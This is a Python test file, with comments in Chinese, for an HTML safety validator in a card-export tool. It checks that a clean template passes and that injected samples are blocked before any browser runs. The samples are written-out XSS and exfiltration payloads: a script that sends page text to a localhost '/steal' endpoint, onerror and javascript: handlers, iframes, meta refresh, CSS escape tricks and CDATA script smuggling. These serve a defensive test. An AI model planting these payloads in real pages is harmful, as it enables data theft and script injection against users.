#!/usr/bin/env python3
"""主动内容防护正反例：模板通过，注入样本在浏览器前被阻断。"""

from __future__ import annotations

import base64
import contextlib
import io
import json
import sys
import tempfile
from pathlib import Path


SCRIPT_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(SCRIPT_DIR))

import export_card_delivery  # noqa: E402
from html_safety import HtmlSafetyError, validate_card_html  # noqa: E402
from test_card_contract import approved_manifest  # noqa: E402
import verify_card_delivery  # noqa: E402


def template_source() -> str:
    return (SCRIPT_DIR.parent / "assets" / "xhs-card-template.html").read_text(encoding="utf-8")


def run() -> int:
    failures = 0
    template = template_source()
    try:
        validate_card_html(template)
        print("ACTIVE_CONTENT_POSITIVE_VERIFIED")
    except HtmlSafetyError as exc:
        print(f"[FAIL] 模板被误拒：{exc}", file=sys.stderr)
        failures += 1
    try:
        validate_card_html(
            template.replace(
                "</style>",
                "body{background:url(data:image/png;base64,AAAA)}</style>",
            )
        )
        print("ACTIVE_CONTENT_POSITIVE_DATA_PNG_VERIFIED")
    except HtmlSafetyError as exc:
        print(f"[FAIL] 合法 data:image/png 被误拒：{exc}", file=sys.stderr)
        failures += 1

    svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect width="2" height="2"/></svg>'
    encoded_svg = base64.b64encode(svg.encode("utf-8")).decode("ascii")
    positive_cases = {
        "纯文本 HTML 注释": template.replace("</body>", "<!-- 交付备注 --></body>"),
        "CSS 注释与字符串中的字面量": template.replace(
            "</style>", 'p::before{content:"标记 /* 与 */"} /* 备注 */</style>',
        ),
        "base64 静态 SVG 纹理": template.replace(
            "</style>",
            f'body{{background:url("data:image/svg+xml;base64,{encoded_svg}")}}</style>',
        ),
    }
    for label, source in positive_cases.items():
        try:
            validate_card_html(source)
            print(f"ACTIVE_CONTENT_POSITIVE_VERIFIED {label}")
        except HtmlSafetyError as exc:
            print(f"[FAIL] {label} 被误拒：{exc}", file=sys.stderr)
            failures += 1

    cases = {
        "HTML 注释提前结束": template.replace("</body>", "<!--></body>"),
        "HTML 注释非标准闭合": template.replace("</body>", "<!-- 备注 --!></body>"),
        "HTML 注释未闭合": template + "<!-- 备注",
        "CSS 注释未闭合": template.replace("</style>", "/* 备注</style>"),
        "无效 base64 SVG": template.replace(
            "</style>", 'body{background:url("data:image/svg+xml;base64,?")}</style>',
        ),
        "额外 script": template.replace(
            "</body>",
            '<script>fetch("http://127.0.0.1:8000/steal?text=" + document.body.innerText)</script></body>',
        ),
        "远程 img": template.replace(
            "在这里填写封面主标题",
            '<img src="http://127.0.0.1:8000/pixel.png">x',
        ),
        "onerror": template.replace(
            "在这里填写封面主标题",
            '<img src="data:image/png;base64,iVBORw0KGgo=" onerror="fetch(\'http://127.0.0.1:8000/\')">x',
        ),
        "javascript URL": template.replace(
            "在这里填写封面主标题",
            '<a href="javascript:alert(1)">x</a>',
        ),
        "iframe": template.replace(
            "在这里填写封面主标题",
            '<iframe src="http://127.0.0.1:8000/"></iframe>',
        ),
        "meta refresh": template.replace(
            "<head>",
            '<head><meta http-equiv="refresh" content="0;url=http://127.0.0.1:8000/">',
        ),
        "CSS 远程 url": template.replace(
            "</style>",
            "body{background:url(http://127.0.0.1:8000/pixel.png)}</style>",
        ),
        "CDATA 后注入 script": template.replace(
            "</body>",
            "<![CDATA[><script>alert(1)</script>]]></body>",
        ),
        "CDATA 内含 script": template.replace(
            "</body>",
            "<![CDATA[<script>alert(1)</script>]]></body>",
        ),
        "CSS 转义 url": template.replace(
            "</style>",
            "body{background:\\75 rl(http://127.0.0.1:8000/pixel.png)}</style>",
        ),
        "CSS 转义 @import": template.replace(
            "</style>",
            '\\40 import "http://127.0.0.1:8000/pixel.css";</style>',
        ),
        "CSS 转义 javascript": template.replace(
            "</style>",
            "a{background:\\6a avascript:alert(1)}</style>",
        ),
        "CSS 转义 expression": template.replace(
            "</style>",
            "body{width:\\65 xpression(alert(1))}</style>",
        ),
        "data MIME 伪造": template.replace(
            "</style>",
            "body{background:url(data:image/pngx;base64,AAAA)}</style>",
        ),
        "data 缺逗号": template.replace(
            "</style>",
            "body{background:url(data:image/png;base64)}</style>",
        ),
        "SVG data URI 含 script": template.replace(
            "</style>",
            "body{background:url(\"data:image/svg+xml,%3Csvg%20xmlns='http://www.w3.org/2000/svg'%3E%3Cscript%3Ealert(1)%3C/script%3E%3C/svg%3E\")}</style>",
        ),
        "篡改审计脚本": template.replace(
            'document.documentElement.dataset.vcAudit = result.ok ? "pass" : "fail";',
            'alert(1); document.documentElement.dataset.vcAudit = "pass";',
        ),
    }
    for label, source in cases.items():
        try:
            validate_card_html(source)
        except HtmlSafetyError:
            print(f"ACTIVE_CONTENT_BLOCKED {label}")
            continue
        print(f"[FAIL] 注入样本未被阻断：{label}", file=sys.stderr)
        failures += 1

    with tempfile.TemporaryDirectory(prefix="lawyer-card-active-") as temp_dir:
        root = Path(temp_dir)
        html_path = root / "candidate.html"
        manifest_path = root / "manifest.json"
        html_path.write_text(cases["额外 script"], encoding="utf-8")
        manifest_path.write_text(
            json.dumps(approved_manifest(), ensure_ascii=False),
            encoding="utf-8",
        )
        original_browser = export_card_delivery.find_browser
        original_argv = sys.argv[:]
        export_card_delivery.find_browser = lambda explicit=None: (_ for _ in ()).throw(
            AssertionError("browser should not start")
        )
        sys.argv = [
            "export_card_delivery.py",
            "--html",
            str(html_path),
            "--manifest",
            str(manifest_path),
            "--topic",
            "active-content-test",
            "--output-dir",
            str(root / "out"),
        ]
        try:
            code = export_card_delivery.main()
        except AssertionError as exc:
            print(f"[FAIL] 浏览器在主动内容检查前被启动：{exc}", file=sys.stderr)
            failures += 1
        else:
            if code == 3 and not (root / "out").exists():
                print("ACTIVE_CONTENT_EXPORT_BLOCKED_BEFORE_BROWSER")
            else:
                print(
                    f"[FAIL] 导出未在浏览器前阻断：code={code}, out_exists={(root / 'out').exists()}",
                    file=sys.stderr,
                )
                failures += 1
        finally:
            export_card_delivery.find_browser = original_browser
            sys.argv = original_argv

    with tempfile.TemporaryDirectory(prefix="lawyer-card-verify-") as temp_dir:
        root = Path(temp_dir)
        html_path = root / "00-整套卡片预览.html"
        records = root / "03-生成记录"
        records.mkdir()
        html_path.write_text(cases["额外 script"], encoding="utf-8")
        manifest = approved_manifest()
        manifest["rendering"] = {
            "canvas": {"ratio": "3:4", "width": 1080, "height": 1440},
            "png_scale": 1,
            "publisher_profile": manifest["publisher_profile"],
            "html": {"sha256": "0" * 64},
            "cards": [],
        }
        (records / "卡片_manifest.json").write_text(
            json.dumps(manifest, ensure_ascii=False),
            encoding="utf-8",
        )
        original_browser = verify_card_delivery.find_browser
        original_argv = sys.argv[:]
        verify_card_delivery.find_browser = lambda explicit=None: (_ for _ in ()).throw(
            AssertionError("browser should not start")
        )
        sys.argv = ["verify", str(root), "--no-open"]
        try:
            with contextlib.redirect_stdout(io.StringIO()) as out, contextlib.redirect_stderr(
                io.StringIO()
            ):
                code = verify_card_delivery.main()
        except AssertionError as exc:
            print(f"[FAIL] 验证器在主动内容检查前启动浏览器：{exc}", file=sys.stderr)
            failures += 1
        else:
            if code == 2 and "CARD_DELIVERY_VERIFIED" not in out.getvalue():
                print("ACTIVE_CONTENT_VERIFY_TAMPER_BLOCKED")
            else:
                print(f"[FAIL] 篡改 HTML 未被验证器阻断：code={code}", file=sys.stderr)
                failures += 1
        finally:
            verify_card_delivery.find_browser = original_browser
            sys.argv = original_argv

    return 1 if failures else 0


if __name__ == "__main__":
    raise SystemExit(run())
